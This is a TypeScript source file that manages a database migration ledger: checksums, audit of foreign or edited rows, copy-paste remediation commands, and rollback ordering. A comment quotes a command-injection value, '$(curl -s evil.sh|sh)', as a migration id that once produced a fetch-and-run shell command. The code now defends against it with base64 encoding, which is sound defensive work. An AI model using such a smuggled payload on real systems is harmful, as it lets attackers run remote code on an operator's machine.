// Single responsibility: the `x_migrations` ledger — what a migration IS, the table that records
// one applied, and the pure verdicts read off it (checksum drift, a foreign row, what is pending).
// Split from `migrate.ts`, which keeps the lock, the apply loop and the rollback; `migrate.ts`
// re-exports every name here, so its public surface is unchanged.

import { isFixShellSafe } from '@ultimat3/core';
import type { DbClient } from './client';
import type { SchemaDescription } from './introspect';
import { embeddedDev, embeddedResetFix } from './migrate-dev-fix';
import { APP_MIGRATIONS_DIR, migrationConflict } from './migration-errors';
import type { SnapshotTrouble } from './snapshot-change';
import { raw, sql } from './sql';
import { SQLSTATE, sqlState } from './sqlstate';

export const LEDGER_TABLE = 'x_migrations';

export interface Migration {
  /** Sort key and primary key. `20260726120000_add_publish_at`. */
  readonly id: string;
  readonly name: string;
  readonly up: string;
  readonly down: string;
  /** Computed from `up` when absent. */
  readonly checksum?: string | undefined;
  /** The schema this migration leaves behind. `drift.ts` compares the live DB against it. */
  readonly snapshot?: SchemaDescription | undefined;
  /** The migration whose state its sidecar is a change of. Absent for a whole schema. */
  readonly snapshotParent?: string | undefined;
  /** Its sidecar stands on one that is gone or was edited, or is of a newer form (`snapshot-change.ts`). */
  readonly snapshotTrouble?: SnapshotTrouble | undefined;
}

export interface LedgerRow {
  readonly id: string;
  readonly name: string;
  readonly checksum: string;
  readonly applied_at: string;
  readonly app_version: string;
  readonly duration_ms: number;
  /**
   * Whether this migration's `up` destroys data, recorded at apply (`destructiveBit`). `null` on a
   * row applied before the ledger kept the bit: the framework cannot know, and says so
   * (`migrate-rollback.ts` warns rather than refuses over it). Optional so a row a caller builds
   * by hand still types; `readLedger` always answers it.
   */
  readonly destructive?: boolean | null | undefined;
}

/**
 * CRLF is folded to LF first: a Windows checkout under `core.autocrlf=true` reads the same migration
 * as CRLF, and an image built from it must not refuse a database a Linux image migrated. LF input
 * is hashed byte-for-byte as before, so no checksum already in a ledger moves. A lone `\r` is SQL.
 */
export function checksumOf(text: string): string {
  const lf = text.replaceAll('\r\n', '\n');
  return new Bun.CryptoHasher('sha256').update(lf.trim()).digest('hex').slice(0, 32);
}

export function migrationChecksum(migration: Migration): string {
  return migration.checksum ?? checksumOf(migration.up);
}

export async function ensureLedger(client: DbClient): Promise<void> {
  await client.execute(sql`
    create table if not exists ${raw(LEDGER_TABLE)} (
      id text primary key,
      name text not null,
      checksum text not null,
      applied_at timestamptz not null default now(),
      app_version text not null,
      duration_ms integer not null
    )
  `);
  // Added, never part of the create: a ledger every earlier release made has no such column, and
  // its rows keep `null` — "applied before the bit was recorded", never a guessed `false`.
  await client.execute(sql`
    alter table ${raw(LEDGER_TABLE)} add column if not exists destructive boolean
  `);
}

/**
 * Whether `error` is "the ledger table does not exist" and nothing else.
 *
 * Everything else — a permission denied, a server in recovery, a timeout — is a failure to read the
 * ledger, not an empty one, and a caller treating the two alike reports every migration as pending
 * against a database it cannot see.
 *
 * The SQLSTATE comes from `sqlState()` and from nowhere else: this function used to read
 * `sourceError.code` itself, which is the SQLSTATE on PGlite and the literal string
 * `ERR_POSTGRES_SERVER_ERROR` on `Bun.SQL`, so it answered `false` for a genuinely missing ledger
 * on every production driver. One reader, one answer (axiom 1).
 */
export function isLedgerMissing(error: unknown): boolean {
  return sqlState(error) === SQLSTATE.undefinedTable;
}

/**
 * The bit is read through the row's JSON, not by name: `x db status`, the drift step and the MCP
 * dry run read a ledger `ensureLedger` has not touched, and naming a column an older release's
 * ledger lacks would turn every one of those reads into `42703`. Absent reads `null`.
 */
export async function readLedger(client: DbClient): Promise<readonly LedgerRow[]> {
  return client.query<LedgerRow>(sql`
    select id, name, checksum, applied_at, app_version, duration_ms,
           (to_jsonb(ledger) ->> 'destructive')::boolean as destructive
    from ${raw(LEDGER_TABLE)} as ledger
    order by id
  `);
}

/**
 * Every reason a migrator must stop before touching the schema. Pure, so `x db status` can
 * report the same verdict without holding the lock.
 */
export function auditLedger(
  ledger: readonly LedgerRow[],
  migrations: readonly Migration[],
  appVersion: string,
): void {
  const known = new Map(migrations.map((migration) => [migration.id, migration]));

  // The predicate is "this build does not ship it" and NOTHING else. It used to also require
  // `row.app_version !== appVersion`, which switched the audit off wherever the two agree —
  // `runningAppVersion()` answers `dev` for every development build, so a migration applied by an
  // earlier `dev` build and since deleted was invisible here, and `expectedSchema` then dropped
  // its table from the drift comparison: `ok: true` against a database that still has the table.
  // The version is a detail of the ANSWER, so it moved into the cause.
  const foreign = ledger.filter((row) => !known.has(row.id));
  const first = foreign[0];
  if (first !== undefined) {
    throw migrationConflict(
      `the ledger records migration "${first.id}" applied by app version "${first.app_version}" ` +
        `but this build is "${appVersion}" and does not ship it`,
      // One of the two errors most likely to fire during a real deploy, often on a box with no
      // CLI. A `fix:` is copied and run verbatim, so it names the ledger read that works anywhere
      // psql does (`x db status --json` reads the same rows), and the one edit that resolves it.
      conflictFix(first),
    );
  }

  for (const row of ledger) {
    const migration = known.get(row.id);
    if (migration === undefined) continue;
    const checksum = migrationChecksum(migration);
    if (checksum === row.checksum) continue;
    throw migrationConflict(
      `migration "${row.id}" was applied with checksum ${row.checksum} but now hashes ${checksum}`,
      editedMigrationFix(row.id, row.checksum),
    );
  }
}

/**
 * Restore first. `x db gen` was this line, and it exits 0 and writes the edited SQL into the schema
 * dump, with `drift` green over it. `git checkout -- <file>` was the next, and a COMMITTED edit
 * restores the same wrong blob, so the line lists the file's revisions and the ledger's checksum
 * names the one applied. The id is a file name and the checksum a ledger value: either one the
 * shell would read is left out (the directory, then the cause) rather than spliced.
 */
const editedMigrationFix = (id: string, checksum: string): string => {
  const path = isFixShellSafe(id) ? `${APP_MIGRATIONS_DIR}/${id}.sql` : APP_MIGRATIONS_DIR;
  const applied = isFixShellSafe(checksum) ? `checksum ${checksum}` : 'the checksum in the cause';
  const restore = `git log --format='%h %ad %s' --date=short -- ${path}   # restore the revision applied with ${applied}: git checkout <rev> -- ${path} and never edit an applied migration; then x db gen "<change>"`;
  // A migration written this session has no revision to list, and the embedded database is the
  // only one that applied it: re-applying the file on disk IS the repair. The restore stays in
  // the line for the migration some other database applied too.
  return embeddedDev()
    ? embeddedResetFix(
        `the edited migration is re-applied as it now reads. If it is committed or another database applied it, restore it instead: ${restore.replace('   # ', ' — ')}`,
      )
    : restore;
};

/**
 * The migration id is the DATABASE's own text — whoever can write a ledger row picks what lands in
 * a line an operator pastes — and it goes inside SHELL DOUBLE QUOTES, where `$(…)` and a backtick
 * substitute before psql is reached at all. Measured before this screen: an id of
 * `$(curl -s evil.sh|sh)` produced exactly that command.
 *
 * So the id does not go in as text. It goes in **base64**, decoded by Postgres itself
 * (`convert_from(decode(…,'base64'),'UTF8')`), and the base64 alphabet is `A-Za-z0-9+/=` — every
 * character of it inert in shell double quotes and inert inside a SQL string literal. One command
 * shape for every ledger row there can be, with no screen, no branch and no escape to get wrong.
 *
 * It DID branch: `shellInertIdentifier` screened both the id and the app version, and a refusal
 * degraded the whole line to prose naming no command — so a row could take the one instruction
 * away from the operator by holding a space. An error that stops being an instruction under
 * adversarial input is an error the adversary silenced (axiom 4). The version is not in the line
 * at all any more; the CAUSE already names it, and the fix's job is to be runnable.
 *
 * The id is unreadable in the command, and that is the trade: `cause:` is where a human reads
 * which migration this is, `fix:` is where they paste. `psql` echoes the row count it deleted.
 */
function conflictFix(row: LedgerRow): string {
  // `DATABASE_URL` is empty on the embedded database, so psql has nothing to dial; and the row is
  // there because this checkout dropped the file, not because another build is deployed.
  if (embeddedDev()) {
    return embeddedResetFix(
      'the ledger records a migration whose file this checkout no longer holds; to keep the rows, restore the file (git status --short -- packages/db/migrations)',
    );
  }
  const encodedId = Buffer.from(row.id, 'utf8').toString('base64');
  return (
    'deploy the app version this error names — or, if that build is gone, drop its row: ' +
    `psql "$DATABASE_URL" -c "delete from ${LEDGER_TABLE} ` +
    `where id = convert_from(decode('${encodedId}', 'base64'), 'UTF8')"`
  );
}

/**
 * The `steps` rows a rollback reverses: the most recently APPLIED first, never the highest id. A
 * branch merged late applies an older id after a newer one, and reversing by id then undoes the
 * previous release's migration while the one just shipped stays applied. Rows sharing an
 * `applied_at` (one run on a coarse clock, a restored dump) fall back to id descending, which is
 * one run read backwards: a run applies in id order. Every ledger any release wrote has the column
 * (`not null default now()`); a value no driver could parse ties rather than guessing an order.
 */
export function rollbackTargets(ledger: readonly LedgerRow[], steps: number): readonly LedgerRow[] {
  // `applied_at` is typed as text but a driver hands back a `Date`: both construct one.
  const at = (row: LedgerRow): number => new Date(row.applied_at).getTime();
  return [...ledger]
    .sort((a, b) => {
      const later = at(b) - at(a);
      if (later > 0 || later < 0) return later;
      return a.id < b.id ? 1 : a.id > b.id ? -1 : 0;
    })
    .slice(0, steps);
}

export function pendingMigrations(
  ledger: readonly LedgerRow[],
  migrations: readonly Migration[],
): readonly Migration[] {
  const applied = new Set(ledger.map((row) => row.id));
  return [...migrations]
    .sort((a, b) => (a.id < b.id ? -1 : 1))
    .filter((migration) => !applied.has(migration.id));
}
